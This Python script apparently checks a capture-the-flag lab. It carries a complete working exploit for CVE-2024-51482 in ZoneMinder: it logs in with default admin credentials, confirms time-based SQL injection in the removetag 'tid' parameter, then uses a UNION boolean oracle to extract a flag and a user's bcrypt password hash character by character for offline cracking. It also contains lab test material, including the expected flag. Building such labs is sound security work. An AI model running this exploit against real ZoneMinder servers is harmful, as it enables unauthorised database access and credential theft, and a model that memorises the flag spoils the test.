#!/usr/bin/env python3
"""Exercise CVE-2024-51482 and prove the Web Flag is extractable via its boolean oracle."""
from __future__ import annotations

import http.cookiejar
import json
import os
import time
import urllib.error
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = os.environ.get("CCTV_BASE_URL", "http://127.0.0.1:18080")
HEADERS = {"User-Agent": "Mozilla/5.0", "Host": "cctv.ttp"}
WEB_FLAG = "TTP{cctv_web_monitor_notes_8e4d6f2a}"
FLAG_QUERY = (
    "(SELECT Data FROM Event_Data "
    "WHERE EventId=999999 AND MonitorId=1 AND FrameId=1)"
)


def assert_orphan_flag_not_exposed(session) -> None:
    event_request = Request(
        f"{BASE}/zm/index.php?view=events",
        headers=HEADERS,
        method="GET",
    )
    with session.open(event_request, timeout=10) as response:
        event_page = response.read()
    if WEB_FLAG.encode("utf-8") in event_page or b"999999" in event_page:
        raise SystemExit("orphan Event_Data Web Flag is exposed on the normal Events page")

    api_request = Request(
        f"{BASE}/zm/api/events.json?sort=Id&direction=desc&limit=100",
        headers=HEADERS,
        method="GET",
    )
    try:
        with session.open(api_request, timeout=10) as response:
            api_status = response.status
            api_body = response.read()
    except urllib.error.HTTPError as error:
        api_status = error.code
        api_body = error.read()

    if api_status not in (200, 401, 403):
        raise SystemExit(f"ZoneMinder Events API returned unexpected HTTP {api_status}")
    if WEB_FLAG.encode("utf-8") in api_body or b"999999" in api_body:
        raise SystemExit("orphan Event_Data Web Flag is exposed through the Events API")
    if api_status == 200:
        try:
            api_data = json.loads(api_body.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError) as error:
            raise SystemExit(f"ZoneMinder Events API returned invalid JSON: {error}") from error
        serialized = json.dumps(api_data, sort_keys=True)
        if WEB_FLAG in serialized or "999999" in serialized:
            raise SystemExit("orphan Event_Data Web Flag is present in Events API data")

    print("Orphan Event_Data Web Flag is hidden from normal Events UI and API: PASS")


def main() -> None:
    cookies = http.cookiejar.CookieJar()
    session = build_opener(HTTPCookieProcessor(cookies))

    login = urlencode({
        "username": "admin",
        "password": "admin",
        "action": "login",
        "view": "postlogin",
    }).encode("ascii")
    request = Request(f"{BASE}/zm/index.php", data=login, headers=HEADERS, method="POST")
    with session.open(request, timeout=10) as response:
        login_status = response.status
        login_url = response.geturl()
        login_body = response.read()

    if not any(cookie.name == "ZMSESSID" for cookie in cookies):
        body_excerpt = login_body[:600].decode("utf-8", "replace")
        raise SystemExit(
            "ZoneMinder admin login did not create a ZMSESSID session: "
            f"status={login_status}, url={login_url}, body={body_excerpt!r}"
        )

    assert_orphan_flag_not_exposed(session)

    def response_for_tid(tid: str) -> tuple[int, bytes]:
        query = urlencode([
            ("view", "request"),
            ("request", "event"),
            ("action", "removetag"),
            ("id", "999999"),
            ("tid", tid),
        ])
        request = Request(f"{BASE}/zm/index.php?{query}", headers=HEADERS, method="GET")
        try:
            with session.open(request, timeout=12) as response:
                return response.status, response.read()
        except urllib.error.HTTPError as error:
            return error.code, error.read()

    def status_for_tid(tid: str) -> int:
        status, _ = response_for_tid(tid)
        return status

    def timed_probe(tid: str) -> tuple[int, float]:
        started = time.monotonic()
        status = status_for_tid(tid)
        return status, time.monotonic() - started

    baseline_status, baseline = timed_probe("1")
    if baseline_status != 200:
        raise SystemExit(f"ZoneMinder baseline request returned HTTP {baseline_status}")

    payload = "1 AND (SELECT 1 FROM (SELECT(SLEEP(2)))test)"
    injected_status, injected = timed_probe(payload)
    delay = injected - baseline
    if injected_status != 200 or delay < 1.5:
        raise SystemExit(
            f"CVE-2024-51482 timing oracle did not trigger: status={injected_status}, "
            f"baseline={baseline:.2f}s injected={injected:.2f}s"
        )
    print(f"CVE-2024-51482 authenticated time-based SQL injection: PASS ({delay:.2f}s delta)")

    def boolean_status(condition: str) -> int:
        # Events_Tags has four columns; AssignedDate (column 3) is TIMESTAMP.
        # Use NOW() rather than a numeric literal so MySQL strict mode accepts
        # the UNION row. Both branches return HTTP 200: true yields {"result":"Ok"},
        # while false reaches the bound DELETE path and yields {"result":"Ok","response":0}.
        status, body = response_for_tid(
            f"0 UNION SELECT 1,2,NOW(),4 WHERE ({condition})"
        )
        if status != 200:
            raise SystemExit(
                f"ZoneMinder boolean oracle returned HTTP {status}: "
                f"{body[:300].decode('utf-8', 'replace')!r}"
            )
        try:
            payload = json.loads(body.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError) as error:
            raise SystemExit(
                f"ZoneMinder boolean oracle returned invalid JSON: {error}"
            ) from error
        if payload.get("result") != "Ok":
            raise SystemExit(f"ZoneMinder boolean oracle returned unexpected JSON: {payload!r}")
        if "response" not in payload:
            return 1
        if payload.get("response") == 0:
            return 0
        raise SystemExit(f"ZoneMinder boolean oracle returned unexpected response: {payload!r}")

    true_status = boolean_status("1=1")
    false_status = boolean_status("1=2")
    if true_status != 1 or false_status != 0:
        raise SystemExit(
            f"ZoneMinder JSON boolean oracle mismatch: true={true_status}, false={false_status}"
        )
    def extract_sql_value(expression: str, max_length: int = 128) -> str:
        low, high = 1, max_length

        # Binary-search the length of the SQL value.
        while low < high:
            middle = (low + high) // 2
            status = boolean_status(f"LENGTH({expression}) > {middle}")

            if status == true_status:
                low = middle + 1
            elif status == false_status:
                high = middle
            else:
                raise SystemExit(f"Unexpected SQLi length oracle status: {status}")

        value_length = low

        if value_length <= 0 or value_length > max_length:
            raise SystemExit(f"Unexpected SQLi value length: {value_length}")

        # Recover each character using ASCII(SUBSTRING()).
        characters = []

        for position in range(1, value_length + 1):
            low, high = 32, 126

            while low < high:
                middle = (low + high) // 2

                status = boolean_status(
                    f"ASCII(SUBSTRING({expression},{position},1)) > {middle}"
                )

                if status == true_status:
                    low = middle + 1
                elif status == false_status:
                    high = middle
                else:
                    raise SystemExit(
                        f"Unexpected SQLi character oracle status at position {position}: {status}"
                    )

            characters.append(chr(low))

        return "".join(characters)
    extracted_web_flag = extract_sql_value(FLAG_QUERY)

    if extracted_web_flag != WEB_FLAG:
        raise SystemExit(
            "CVE-2024-51482 returned a Web Flag that differs from the Flag Manifest: "
            f"{extracted_web_flag!r}"
        )

    print(f"WEB_FLAG={extracted_web_flag}")
    print("CVE-2024-51482 boolean SQLi extracted the Web Flag character by character: PASS")

    # Recover the mark bcrypt hash through the same authenticated boolean oracle.
    # The hash is cracked offline by John using the pinned RockYou-10 subset.
    hash_expression = "(SELECT Password FROM Users WHERE Username='mark')"
    low, high = 1, 128
    while low < high:
        middle = (low + high) // 2
        status = boolean_status(f"LENGTH({hash_expression}) > {middle}")
        if status == true_status:
            low = middle + 1
        elif status == false_status:
            high = middle
        else:
            raise SystemExit(f"Unexpected SQLi hash-length oracle status: {status}")
    hash_length = low
    if hash_length != 60:
        raise SystemExit(f"Unexpected mark bcrypt hash length: {hash_length}")

    recovered = []
    for position in range(1, hash_length + 1):
        low, high = 33, 126
        while low < high:
            middle = (low + high) // 2
            status = boolean_status(
                f"ASCII(SUBSTRING({hash_expression},{position},1)) > {middle}"
            )
            if status == true_status:
                low = middle + 1
            elif status == false_status:
                high = middle
            else:
                raise SystemExit(
                    f"Unexpected SQLi bcrypt character oracle status at position {position}: {status}"
                )
        recovered.append(chr(low))

    mark_hash = "".join(recovered)
    if not mark_hash.startswith("$2y$10$") or len(mark_hash) != 60:
        raise SystemExit(f"SQLi returned an invalid mark bcrypt hash: {mark_hash!r}")
    print(f"MARK_BCRYPT_HASH={mark_hash}")
    print("CVE-2024-51482 boolean SQLi extracted mark bcrypt hash: PASS")


if __name__ == "__main__":
    main()
